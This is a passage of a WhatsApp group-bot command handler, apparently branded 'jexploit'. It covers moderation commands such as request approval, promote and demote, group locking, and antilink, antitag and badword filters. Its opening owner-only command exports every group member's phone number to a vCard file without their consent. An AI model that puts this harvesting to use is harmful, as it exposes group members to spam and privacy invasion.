        if (!Access) return reply("*_This command is for the owner only_*");

        let card = quoted || m; // Handle if quoted message exists
        let cmiggc = groupMetadata;
        const { participants } = groupMetadata;
        
        let orgiggc = participants.map(a => a.id);
        let vcard = '';
        let noPort = 0;
        
        for (let a of cmiggc.participants) {
            vcard += `BEGIN:VCARD\nVERSION:3.0\nFN:[${noPort++}] +${a.id.split("@")[0]}\nTEL;type=CELL;type=VOICE;waid=${a.id.split("@")[0]}:+${a.id.split("@")[0]}\nEND:VCARD\n`;
        }

        let nmfilect = './contacts.vcf';
        reply('Saving ' + cmiggc.participants.length + ' participants contact');

        fs.writeFileSync(nmfilect, vcard.trim());
        await sleep(2000);

        await conn.sendMessage(from, {
            document: fs.readFileSync(nmfilect), 
            mimetype: 'text/vcard', 
            fileName: 'jexploit.vcf', 
            caption: `\nDone saving.\nGroup Name: *${cmiggc.subject}*\nContacts: *${cmiggc.participants.length}*\n> Powered by ${global.botname} `}, { quoted: mek });

        fs.unlinkSync(nmfilect); // Cleanup the file after sending
    } catch (err) {
        reply(err.toString());
    }
}
break
case 'approve': {
if (!m.isGroup) return reply(mess.group)
if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

const responseList = await conn.groupRequestParticipantsList(m.chat);

if (responseList.length === 0) return reply("*No pending requests detected at the moment!*");

for (const participan of responseList) {
    const response = await conn.groupRequestParticipantsUpdate(
        m.chat, 
        [participan.jid], // Approve/reject each participant individually
        "approve" // or "reject"
    );
    console.log(response);
}
reply(`*${global.botname} has approved all pending requests✅*`);

}
break
case "listrequest":
case "listreq":
case "pending": {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    const groupId = m.chat;
    await listGroupRequests(conn, m, groupId);
}
break
case "approveall":
case "acceptall":
case "approve-all": {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    const groupId = m.chat;
    await approveAllRequests(conn, m, groupId);
}
break

case "disapproveall":
case "rejectall":
case "declineall":
case "disapprove-all": {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    const groupId = m.chat;
    await disapproveAllRequests(conn, m, groupId);
}
break
case "mediatag": {
        if (!m.isGroup) return reply(mess.group);
  
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        
        if (!m.quoted) return reply(`Reply to any media with caption ${prefix + command}`);

        conn.sendMessage(m.chat, {
          forward: m.quoted.fakeObj,
          mentions: participants.map((a) => a.id),
        });
}
break
case "promote":
case "upgrade": {
if (!Access) return reply(mess.owner);
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
       
    let target = m.mentionedJid[0] 
      ? m.mentionedJid[0] 
      : m.quoted 
      ? m.quoted.sender 
      : text.replace(/\D/g, "") 
      ? text.replace(/\D/g, "") + "@s.whatsapp.net" 
      : null;

    if (!target) return reply("⚠ *Mention or reply to a user to promote!*");

    try {
      await conn.groupParticipantsUpdate(m.chat, [target], "promote");
      reply(`✅ *User promoted successfully!*`);
    } catch (error) {
      reply("❌ *Failed to promote user. They might already be an admin or the bot lacks permissions.*");
    }
  }
break
case "demote":
case "downgrade": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
    
    let target = m.mentionedJid[0] 
      ? m.mentionedJid[0] 
      : m.quoted 
      ? m.quoted.sender 
      : text.replace(/\D/g, "") 
      ? text.replace(/\D/g, "") + "@s.whatsapp.net" 
      : null;

    if (!target) return reply("⚠ *Mention or reply to a user to demote!*");

    try {
      await conn.groupParticipantsUpdate(m.chat, [target], "demote");
      reply(`✅ *User demoted successfully!*`);
    } catch (error) {
      reply("❌ *Failed to demote user. They might already be a member or the bot lacks permissions.*");
    }
}
break
case " getgrouppp": {
if (!m.isGroup) return reply(mess.group);

    try {
      const ppUrl = await conn.profilePictureUrl(m.chat, 'image');

      await conn.sendMessage(m.chat, 
        { 
          image: { url: ppUrl }, 
          caption: `🔹 *This Group's Profile Picture*`
        }, 
        { quoted: m }
      );
    } catch {
      await conn.sendMessage(m.chat, 
        { 
          image: { url: 'https://cdn.pixabay.com/photo/2015/10/05/22/37/blank-profile-picture-973460_960_720.png?q=60' }, 
          caption: '⚠️ No profile picture found for this group.'
        }, 
        { quoted: m }
      );
    }
}

break
case "online":
case "listonline": {
    if (!m.isGroup) return reply(mess.group);
    
    try {
        let id = args[0] && /\d+\-\d+@g.us/.test(args[0]) ? args[0] : m.chat;
        
        // Safely check if presences exist
        let presences = store.presences && store.presences[id] ? store.presences[id] : null;
        
        if (!presences || Object.keys(presences).length === 0) {
            return reply('*No online members detected in this group.*');
        }

        // Safely get online members
        let onlineMembers = [];
        try {
            onlineMembers = [...Object.keys(presences), botNumber];
        } catch (e) {
            console.error('Error getting online members:', e);
            return reply('*Error detecting online members.*');
        }

        // Filter out invalid entries and ensure they're valid JIDs
        const validOnlineMembers = onlineMembers.filter(member => 
            member && typeof member === 'string' && member.includes('@')
        );

        if (validOnlineMembers.length === 0) {
            return reply('*No online members detected in this group.*');
        }

        let liston = 1;
        const onlineListText = '*ONLINE MEMBERS IN THIS GROUP*\n\n' + 
            validOnlineMembers.map(v => {
                const username = v.replace(/@.+/, '');
                return `${liston++}. @${username}`;
            }).join('\n');

        // Send message with mentions
        await conn.sendMessage(
            m.chat,
            {
                text: onlineListText,
                mentions: validOnlineMembers
            },
            { quoted: m }
        );
        
    } catch (error) {
        console.error('Error in listonline command:', error);
        reply('*An error occurred while checking online members.*');
    }
    
}
break
case "editinfo": {
       if (!m.isGroup) return reply(mess.group);

        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);

        if (args[0] === "on") {
            await conn.groupSettingUpdate(m.chat, "unlocked").then(
                (res) => reply(`*Successful, members can edit group info*`)
            );
        } else if (args[0] === "off") {
            await conn.groupSettingUpdate(m.chat, "locked").then((res) =>
                reply(`*Successful, members cannot edit group info*`)
            );
        } else {
            reply(`Example ${prefix + command} on/off`);
        }
}
break
case "invite": {
        if (!m.isGroup) return reply(mess.group);
 
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
       
        if (!text)
            return reply(
                `*Enter the number you want to invite to this group*\n\nExample :\n${prefix + command} 256742932677`
            );
        if (text.includes("+"))
            return reply(`*Enter the number together without* *+*`);
        if (isNaN(text))
            return reply(
                `*Enter only the numbers with your country code without spaces*`
            );

        let group = m.chat;
        let link = "https://chat.whatsapp.com/" + (await conn.groupInviteCode(group));
        await conn.sendMessage(text + "@s.whatsapp.net", {
            text: `*GROUP INVITATION*\n\nSomeone invites you to join this group: \n\n${link}`,
            mentions: [m.sender],
        });
        reply(`*Successfully sent invite link*`);
}
break
case "linkgc": {
if (!Access) return reply(mess.owner);
        if (!m.isGroup) return reply(mess.group);

    let response = await conn.groupInviteCode(m.chat);
    conn.sendText(
      m.chat,
      `*GROUP LINK*\n\n*NAME:* ${groupMetadata.subject}\n\n*OWNER:* ${groupMetadata.owner !== undefined ? "+" + groupMetadata.owner.split`@`[0] : "Unknown"}\n\n*ID:* ${groupMetadata.id}\n\n*LINK:* https://chat.whatsapp.com/${response}\n\n*MEMBERS:* ${groupMetadata.participants.length}`,
      m,
      {
        detectLink: true,
      }
    );
}
break
case "'unlockgc'": {
try {
        if (!isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        
        await conn.groupSettingUpdate(from, "unlocked");
        reply("🔓 Group settings are now unlocked", {
            contextInfo: {
                forwardingScore: 999,
                isForwarded: true
            }
        });

    } catch (error) {
        console.error("UnlockGS Error:", error);
        reply("❌ Failed to unlock group settings");
    }
}
break
case "lockgcsettings":
case "lockgc": {
try {
        if (!isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        await conn.groupSettingUpdate(from, 'locked');
        reply("🔒 Group settings are now locked (admins only)", {
            contextInfo: {
                forwardingScore: 999,
                isForwarded: true
            }
        });

    } catch (error) {
        console.error("LockGS Error:", error);
        reply("❌ Failed to lock group settings");
    }
}
break
case "unlockgcsettings":
case "unlockgc": {
    try {
       if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        await conn.groupSettingUpdate(from, 'unlocked');
        reply("🔓 Group settings are now unlocked (all participants)", {
            contextInfo: {
                forwardingScore: 999,
                isForwarded: true
            }
        });

    } catch (error) {
        console.error("UnlockGS Error:", error);
        reply("❌ Failed to unlock group settings");
    }
}
break
case "adminapproval": {
    try {
       if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        // Get current group settings to check current state
        const groupMetadata = await conn.groupMetadata(from);
        
        // Toggle admin approval mode
        await conn.groupSettingUpdate(from, groupMetadata.announce ? 'not_announcement' : 'announcement');
        
        const newState = groupMetadata.announce ? "OFF" : "ON";
        reply(`✅ Admin approval mode turned ${newState}`, {
            contextInfo: {
                forwardingScore: 999,
                isForwarded: true
            }
        });

    } catch (error) {
        console.error("AdminApproval Error:", error);
        reply("❌ Failed to toggle admin approval mode");
    }
}
break
case "closetime": {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    

    // Check if both arguments are provided
    if (!args[0] || !args[1]) {
        return reply("*Usage:*\n.closetime [duration] [unit]\n\n*Select unit:*\nseconds\nminutes\nhours\ndays\n\n*Example:*\n10 seconds");
    }

    const duration = args[0];
    const unit = args[1].toLowerCase();

    let timer;
    switch (unit) {
        case "seconds":
            timer = duration * 1000;
            break;
        case "minutes":
            timer = duration * 60000;
            break;
        case "hours":
            timer = duration * 3600000;
            break;
        case "days":
            timer = duration * 86400000;
            break;
        default:
            return reply("*Select unit:*\nseconds\nminutes\nhours\ndays\n\n*Example:*\n10 seconds");
    }

    reply(`*Closing group after ${duration} ${unit}*`);
    setTimeout(() => {
        conn.groupSettingUpdate(m.chat, "announcement");
        reply("*Group closed by admin. Only admins can send messages.*");
    }, timer);
}
break
case "opentime": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);

    const duration = args[0];
    if (!args[1] || typeof args[1] !== 'string') return reply("*Select unit:*\nseconds\nminutes\nhours\ndays\n\n*Example:*\n10 seconds");
    const unit = args[1].toLowerCase();

    let timer;
    switch (unit) {
        case "seconds":
            timer = duration * 1000;
            break;
        case "minutes":
            timer = duration * 60000;
            break;
        case "hours":
            timer = duration * 3600000;
            break;
        case "days":
            timer = duration * 86400000;
            break;
        default:
            return reply("*Select unit:*\nseconds\nminutes\nhours\ndays\n\n*Example:*\n10 seconds");
    }

    reply(`*Opening group after ${duration} ${unit}*`);
    setTimeout(() => {
        conn.groupSettingUpdate(m.chat, "not_announcement");
        reply("*Group opened by admin. Members can now send messages.*");
    }, timer);
}
break
case "totalmembers": {
if (!m.isGroup) return reply(mess.group);
   
    await conn.sendMessage(
      m.chat,
      {
        text: `*GROUP*: ${groupMetadata.subject}\n*MEMBERS*: ${participants.length}`,
      },
      { quoted: m, ephemeralExpiration: 86400 }
    );
}
break
case "mediatag": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        if (!m.quoted) return reply(`Reply to any media with caption ${prefix + command}`);

        conn.sendMessage(m.chat, {
          forward: m.quoted.fakeObj,
          mentions: participants.map((a) => a.id),
        });
}
break
case "poll": {
if (!Access) return reply(mess.owner);
        if (!m.isGroup) return reply(mess.group);
        let [poll, opt] = text.split("|");
        if (text.split("|") < 2)
            return await reply(
                `Enter a question and at least 2 options\nExample: ${prefix}poll Who is best player?|Messi,Ronaldo,None...`
            );
        let options = [];
        for (let i of opt.split(",")) {
            options.push(i);
        }
        
        await conn.sendMessage(m.chat, {
            poll: {
                name: poll,
                values: options,
            },
        });
}
break
case 'antilink': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin && !Access) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    const mode = args[0]?.toLowerCase();
    const action = args[1]?.toLowerCase(); // Get second argument (on/off)
    
    // Show help if no arguments
    if (!mode) {
        const status = await db.getGroupSetting(botNumber, m.chat, 'antilink', false);
        const currentMode = await db.getGroupSetting(botNumber, m.chat, 'antilinkmode', 'delete');
        return reply(`*ANTILINK SETTINGS*\n\nStatus: ${status ? '✅ ON' : '❌ OFF'}\nMode: ${currentMode}\n\nOptions:\n• ${prefix}antilink on\n• ${prefix}antilink off\n• ${prefix}antilink delete\n• ${prefix}antilink warn\n• ${prefix}antilink kick\n• ${prefix}antilink delete off\n• ${prefix}antilink warn off\n• ${prefix}antilink kick off`);
    }
    
    // Handle on/off (global toggle)
    if (mode === 'on') {
        await db.setGroupSetting(botNumber, m.chat, 'antilink', true);
        return reply('✅ Antilink has been enabled');
    }
    
    if (mode === 'off') {
        await db.setGroupSetting(botNumber, m.chat, 'antilink', false);
        return reply('✅ Antilink has been disabled');
    }
    
    // Handle mode settings with on/off action
    if (mode === 'delete' || mode === 'warn' || mode === 'kick') {
        
        // If user wants to turn this specific mode ON
        if (action === 'on') {
            await db.setGroupSetting(botNumber, m.chat, 'antilinkmode', mode);
            await db.setGroupSetting(botNumber, m.chat, 'antilink', true);
            return reply(`✅ *Successfully enabled antilink ${mode} mode*`);
        }
        
        // If user wants to turn this specific mode OFF
        if (action === 'off') {
            // Check what the current mode is
            const currentMode = await db.getGroupSetting(botNumber, m.chat, 'antilinkmode', 'delete');
            
            // If the current mode matches what they're trying to turn off
            if (currentMode === mode) {
                // Disable antilink completely
                await db.setGroupSetting(botNumber, m.chat, 'antilink', false);
                return reply(`✅ *Antilink has been disabled*`);
            } else {
                // They're trying to turn off a mode that's not active
                return reply(`⚠️ *Antilink is currently in ${currentMode} mode, not ${mode} mode*\n\nUse .antilink off to disable completely.`);
            }
        }
        
        // If no action specified (just ".antilink delete" without on/off)
        if (!action) {
            await db.setGroupSetting(botNumber, m.chat, 'antilinkmode', mode);
            await db.setGroupSetting(botNumber, m.chat, 'antilink', true);
            return reply(`✅ *Successfully enabled antilink ${mode} mode*`);
        }
    }
    
    reply(`Invalid option! Use: on, off, delete, warn, kick, or [mode] on/off`);
    break;
}
case 'allowlink': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin && !Access) return reply(mess.admin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    const action = args[0]?.toLowerCase();
    
    // Get target user from:
    // 1. Mentioned user
    // 2. Quoted message sender
    // 3. Argument (phone number)
    let target = m.mentionedJid[0] || (m.quoted ? m.quoted.sender : args[1]);
    
    if (!action) {
        const allowed = await db.getGroupSetting(botNumber, m.chat, 'allowlink', []);
        return reply(`*📋 ALLOWLINK COMMANDS*\n\n• ${prefix}allowlink add @user (or reply to their message)\n• ${prefix}allowlink remove @user (or reply to their message)\n• ${prefix}allowlink list\n• ${prefix}allowlink clear\n\nTotal allowed: ${allowed.length}`);
    }
    
    // ADD USER
    if (action === 'add') {
        if (!target) return reply('❌ Please mention the user, reply to their message, or provide their number!\nExample: .allowlink add @user');
        
        const jid = target.includes('@s.whatsapp.net') ? target : target + '@s.whatsapp.net';
        let allowed = await db.getGroupSetting(botNumber, m.chat, 'allowlink', []);
        
        if (allowed.includes(jid)) {
            return reply(`❌ @${jid.split('@')[0]} is already in allowlist`, { mentions: [jid] });
        }
        
        allowed.push(jid);
        await db.setGroupSetting(botNumber, m.chat, 'allowlink', allowed);
        
        // Get username for better response
        const name = await conn.getName(jid) || jid.split('@')[0];
        return reply(`✅ @${name} can now post links`, { mentions: [jid] });
    }
    
    // REMOVE USER
    if (action === 'remove') {
        if (!target) return reply('❌ Please mention the user, reply to their message, or provide their number!\nExample: .allowlink remove @user');
        
        const jid = target.includes('@s.whatsapp.net') ? target : target + '@s.whatsapp.net';
        let allowed = await db.getGroupSetting(botNumber, m.chat, 'allowlink', []);
        
        const index = allowed.indexOf(jid);
        if (index === -1) {
            return reply(`❌ @${jid.split('@')[0]} is not in allowlist`, { mentions: [jid] });
        }
        
        allowed.splice(index, 1);
        await db.setGroupSetting(botNumber, m.chat, 'allowlink', allowed);
        
        const name = await conn.getName(jid) || jid.split('@')[0];
        return reply(`✅ @${name} removed from allowlist`, { mentions: [jid] });
    }
    
    // LIST ALLOWED USERS
    if (action === 'list') {
        let allowed = await db.getGroupSetting(botNumber, m.chat, 'allowlink', []);
        
        if (allowed.length === 0) {
            return reply('📋 No users are allowed to post links');
        }
        
        let msg = `*📋 ALLOWED USERS (${allowed.length})*\n\n`;
        allowed.forEach((jid, i) => {
            msg += `${i + 1}. @${jid.split('@')[0]}\n`;
        });
        
        return conn.sendMessage(m.chat, { 
            text: msg, 
            mentions: allowed 
        }, { quoted: m });
    }
    
    // CLEAR ALL ALLOWED USERS
    if (action === 'clear') {
        await db.setGroupSetting(botNumber, m.chat, 'allowlink', []);
        return reply('✅ All users removed from allowlist');
    }
    
    reply(`❌ Invalid action! Use: add, remove, list, clear`);
    break;
}
case "antidemote":
case "antidm": {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin && !Access) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

    const mode = args[0]?.toLowerCase();
    
    if (!mode) {
        const enabled = await db.getGroupSetting(botNumber, m.chat, 'antidemote', false);
        const action = await db.getGroupSetting(botNumber, m.chat, 'antidemoteaction', 'revert');
        
        const actionLabels = {
            'revert': '🔄 Revert — restore demoted admin',
            'kick': '🚫 Kick — remove both parties',
            'demote': '⬇️ Demote — demote the demoter'
        };
        
        return reply(`🛡️ *ANTIDEMOTE SETTINGS*\n\n` +
                     `Status: *${enabled ? '✅ ON' : '❌ OFF'}*\n` +
                     `Action: *${enabled ? (actionLabels[action] || action) : '—'}*\n\n` +
                     `*Commands:*\n` +
                     `• ${prefix}antidemote on — Enable\n` +
                     `• ${prefix}antidemote off — Disable\n` +
                     `• ${prefix}antidemote revert — Restore demoted admin\n` +
                     `• ${prefix}antidemote kick — Kick both parties\n` +
                     `• ${prefix}antidemote demote — Demote the demoter`);
    }
    
    if (mode === 'on') {
        await db.setGroupSetting(botNumber, m.chat, 'antidemote', true);
        const action = await db.getGroupSetting(botNumber, m.chat, 'antidemoteaction', 'revert');
        const actionLabels = { 'revert': 'revert', 'kick': 'kick', 'demote': 'demote' };
        return reply(`✅ *AntiDemote enabled* — Action: *${actionLabels[action] || action}*`);
    }
    
    if (mode === 'off') {
        await db.setGroupSetting(botNumber, m.chat, 'antidemote', false);
        return reply(`✅ *AntiDemote disabled*`);
    }
    
    if (['revert', 'kick', 'demote'].includes(mode)) {
        await db.setGroupSetting(botNumber, m.chat, 'antidemoteaction', mode);
        await db.setGroupSetting(botNumber, m.chat, 'antidemote', true);
        
        const labels = {
            'revert': '🔄 Revert — restore demoted admin',
            'kick': '🚫 Kick — remove both parties',
            'demote': '⬇️ Demote — demote the demoter'
        };
        return reply(`✅ *AntiDemote action set to:* ${labels[mode]}`);
    }
    
    reply(`❌ Invalid option! Use: on, off, revert, kick, demote`);
    break;
}
case "antipromote":
case "antipm": {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin && !Access) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

    const mode = args[0]?.toLowerCase();
    
    if (!mode) {
        const enabled = await db.getGroupSetting(botNumber, m.chat, 'antipromote', false);
        const action = await db.getGroupSetting(botNumber, m.chat, 'antipromoteaction', 'revert');
        
        const actionLabels = {
            'revert': '🔄 Revert — demote promoted member',
            'kick': '🚫 Kick — remove both parties',
            'demote': '⬇️ Demote — demote both parties'
        };
        
        return reply(`🛡️ *ANTIPROMOTE SETTINGS*\n\n` +
                     `Status: *${enabled ? '✅ ON' : '❌ OFF'}*\n` +
                     `Action: *${enabled ? (actionLabels[action] || action) : '—'}*\n\n` +
                     `*Commands:*\n` +
                     `• ${prefix}antipromote on — Enable\n` +
                     `• ${prefix}antipromote off — Disable\n` +
                     `• ${prefix}antipromote revert — Demote promoted member\n` +
                     `• ${prefix}antipromote kick — Kick both parties\n` +
                     `• ${prefix}antipromote demote — Demote both parties`);
    }
    
    if (mode === 'on') {
        await db.setGroupSetting(botNumber, m.chat, 'antipromote', true);
        const action = await db.getGroupSetting(botNumber, m.chat, 'antipromoteaction', 'revert');
        const actionLabels = { 'revert': 'revert', 'kick': 'kick', 'demote': 'demote' };
        return reply(`✅ *AntiPromote enabled* — Action: *${actionLabels[action] || action}*`);
    }
    
    if (mode === 'off') {
        await db.setGroupSetting(botNumber, m.chat, 'antipromote', false);
        return reply(`✅ *AntiPromote disabled*`);
    }
    
    if (['revert', 'kick', 'demote'].includes(mode)) {
        await db.setGroupSetting(botNumber, m.chat, 'antipromoteaction', mode);
        await db.setGroupSetting(botNumber, m.chat, 'antipromote', true);
        
        const labels = {
            'revert': '🔄 Revert — demote promoted member back',
            'kick': '🚫 Kick — remove both parties from group',
            'demote': '⬇️ Demote — demote both promoter and promoted'
        };
        return reply(`✅ *AntiPromote action set to:* ${labels[mode]}`);
    }
    
    reply(`❌ Invalid option! Use: on, off, revert, kick, demote`);
    break;
}
case 'antitag': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin && !Access) return reply(mess.admin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    const mode = args[0]?.toLowerCase();
    const action = args[1]?.toLowerCase();
    
    // Delete mode
    if (mode === 'delete' && action === 'on') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagmode', 'delete');
        await db.setGroupSetting(botNumber, m.chat, 'antitag', true);
        return reply('✅ *Successfully enabled antitag delete mode*');
    }
    if (mode === 'delete' && action === 'off') {
        await db.setGroupSetting(botNumber, m.chat, 'antitag', false);
        return reply('*Successfully disenabled antitag delete mode*');
    }
    
    // Warn mode
    if (mode === 'warn' && action === 'on') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagmode', 'warn');
        await db.setGroupSetting(botNumber, m.chat, 'antitag', true);
        return reply('✅ *Successfully enabled antitag warn mode*');
    }
    if (mode === 'warn' && action === 'off') {
        await db.setGroupSetting(botNumber, m.chat, 'antitag', false);
        return reply('*Successfully disenabled antitag warn mode*');
    }
    
    // Kick mode
    if (mode === 'kick' && action === 'on') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagmode', 'kick');
        await db.setGroupSetting(botNumber, m.chat, 'antitag', true);
        return reply('✅ *Successfully enabled antitag kick mode*');
    }
    if (mode === 'kick' && action === 'off') {
        await db.setGroupSetting(botNumber, m.chat, 'antitag', false);
        return reply('*Successfully disenabled antitag kick mode*');
    }
    
    // Show help if invalid
    reply('❌ Use: delete on/off, warn on/off, kick on/off');
    break;
}
case 'antitagadmin':
case 'antitagadm': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin && !Access) return reply(mess.admin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    const mode = args[0]?.toLowerCase();
    
    if (!mode) {
        const status = await db.getGroupSetting(botNumber, m.chat, 'antitagadmin', false);
        const currentAction = await db.getGroupSetting(botNumber, m.chat, 'antitagadminaction', 'warn');
        return reply(`*👑 ANTITAG ADMIN SETTINGS*\n\nStatus: ${status ? '✅ ON' : '❌ OFF'}\nAction: ${currentAction}\n\nOptions:\n• ${prefix}antitagadmin on\n• ${prefix}antitagadmin off\n• ${prefix}antitagadmin delete\n• ${prefix}antitagadmin warn\n• ${prefix}antitagadmin kick`);
    }
    
    // Handle on/off
    if (mode === 'on') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagadmin', true);
        return reply('✅ Anti-tag admin has been enabled');
    }
    
    if (mode === 'off') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagadmin', false);
        return reply('✅ Anti-tag admin has been disabled');
    }
    
    // Handle action settings
    if (mode === 'delete') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagadminaction', 'delete');
        await db.setGroupSetting(botNumber, m.chat, 'antitagadmin', true); // Auto-enable
        return reply('✅ *Successfully enabled antitagadmin delete mode*');
    }
    
    if (mode === 'warn') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagadminaction', 'warn');
        await db.setGroupSetting(botNumber, m.chat, 'antitagadmin', true); // Auto-enable
        return reply('✅ *Successfully enabled antitagadmin warn mode*');
    }
    
    if (mode === 'kick') {
        await db.setGroupSetting(botNumber, m.chat, 'antitagadminaction', 'kick');
        await db.setGroupSetting(botNumber, m.chat, 'antitagadmin', true); // Auto-enable
        return reply('✅ *Successfully enabled antitagadmin kick mode*');
    }
    
    reply(`❌ Invalid option! Use: on, off, delete, warn, kick`);
    break;
}
case "antibadword": {
if (!isGroup) return reply(global.mess.notgroup);
            if (!m.isAdmin) return reply(global.mess.notadmin);
            if (!m.isBotAdmin) return reply(global.mess.botadmin);

        const chatId = m.chat;
        const mode = args[0]?.toLowerCase();
        const action = args[1]?.toLowerCase();

        // Show help if no arguments
        if (!mode) {
            const status = await db.getGroupSetting(botNumber, chatId, 'antibadword', false);
            const currentAction = await db.getGroupSetting(botNumber, chatId, 'badwordaction', 'delete');
            const badwords = await db.getGroupSetting(botNumber, chatId, 'badwords', []);
            
            let helpText = `╭──❖ 「 ANTIBADWORD 」 ❖──
│
│  *Status* : ${status ? '✅ ON' : '❌ OFF'}
│  *Action* : ${currentAction}
│  *Words*  : ${badwords.length}
│
│  *Commands:*
│  • ${prefix}antibadword delete on
│  • ${prefix}antibadword delete off
│  • ${prefix}antibadword warn on
│  • ${prefix}antibadword warn off
│  • ${prefix}antibadword kick on
│  • ${prefix}antibadword kick off
│  • ${prefix}antibadword add <word>
│  • ${prefix}antibadword remove <word>
│  • ${prefix}antibadword list
│  • ${prefix}antibadword clear
│
│  *Examples:*
│  • ${prefix}antibadword delete on
│  • ${prefix}antibadword add fuck
│
╰─────────❖`;

            return reply(helpText);
        }

        // Handle add word
        if (mode === 'add') {
            const word = action;
            if (!word) return reply('❌ Please provide a word to add.\nExample: .antibadword add fuck');
            
            let badwords = await db.getGroupSetting(botNumber, chatId, 'badwords', []);
            if (badwords.includes(word.toLowerCase())) {
                return reply(`The word "${word}" is already in the list.`);
            }
            
            badwords.push(word.toLowerCase());
            await db.setGroupSetting(botNumber, chatId, 'badwords', badwords);
            
            return reply(`✅ Added *${word}* to badword list.\nTotal badwords: ${badwords.length}`);
        }

        // Handle remove word
        if (mode === 'remove') {
            const word = action;
            if (!word) return reply('Please provide a word to remove.\nExample: .antibadword remove fuck');
            
            let badwords = await db.getGroupSetting(botNumber, chatId, 'badwords', []);
            const index = badwords.indexOf(word.toLowerCase());
            
            if (index === -1) {
                return reply(`The word "${word}" is not in the list.`);
            }
            
            badwords.splice(index, 1);
            await db.setGroupSetting(botNumber, chatId, 'badwords', badwords);
            
            return reply(`✅ Removed *${word}* from badword list.\nTotal badwords: ${badwords.length}`);
        }

        // Handle list
        if (mode === 'list') {
            let badwords = await db.getGroupSetting(botNumber, chatId, 'badwords', []);
            
            if (badwords.length === 0) {
                return reply('📋 No badwords added yet. Use `.antibadword add <word>` to add some.');
            }
            
            let listText = `╭──❖ 「 BADWORD LIST 」 ❖──\n│\n`;
            badwords.forEach((word, i) => {
                listText += `│  ${i + 1}. ${word}\n`;
            });
            listText += `│\n╰─────────❖`;
            
            return reply(listText);
        }

        // Handle clear
        if (mode === 'clear') {
            await db.setGroupSetting(botNumber, chatId, 'badwords', []);
            return reply('✅ All badwords have been cleared from the list.');
        }

        // Handle action modes (delete, warn, kick)
        if (['delete', 'warn', 'kick'].includes(mode)) {
            if (!action || !['on', 'off'].includes(action)) {
                return reply(`❌ Please specify on or off.\nExample: .antibadword ${mode} on`);
            }

            const enabled = action === 'on';
            
            // Set the action type
            await db.setGroupSetting(botNumber, chatId, 'badwordaction', mode);
            // Enable/disable the feature
            await db.setGroupSetting(botNumber, chatId, 'antibadword', enabled);
            
            return reply(`✅ Antibadword *${mode}* has been *${action}* for this group.`);
        }

        // Invalid command
        reply('❌ Invalid command! Use `.antibadword` to see available commands.');
}
break
case "antisticker": {
            if (!isGroup) return reply(global.mess.notgroup);
            if (!m.isAdmin) return reply(global.mess.notadmin);
            if (!m.isBotAdmin) return reply(global.mess.botadmin);
            

        const chatId = m.chat;
        const mode = args[0]?.toLowerCase();
        const action = args[1]?.toLowerCase();

        // Show help if no arguments
        if (!mode) {
            const status = await db.getGroupSetting(botNumber, chatId, 'antisticker', false);
            const currentAction = await db.getGroupSetting(botNumber, chatId, 'antistickeraction', 'delete');
            
            let helpText = `╭──❖ 「 ANTISTICKER 」 ❖──
│
│  *Status* : ${status ? '✅ ON' : '❌ OFF'}
│  *Action* : ${currentAction}
│
│  *Commands:*
│  • ${prefix}antisticker delete on
│  • ${prefix}antisticker delete off
│  • ${prefix}antisticker warn on
│  • ${prefix}antisticker warn off
│  • ${prefix}antisticker kick on
│  • ${prefix}antisticker kick off
│
│  *Examples:*
│  • ${prefix}antisticker delete on
│  • ${prefix}antisticker warn on
│
╰─────────❖`;

            return reply(helpText);
        }

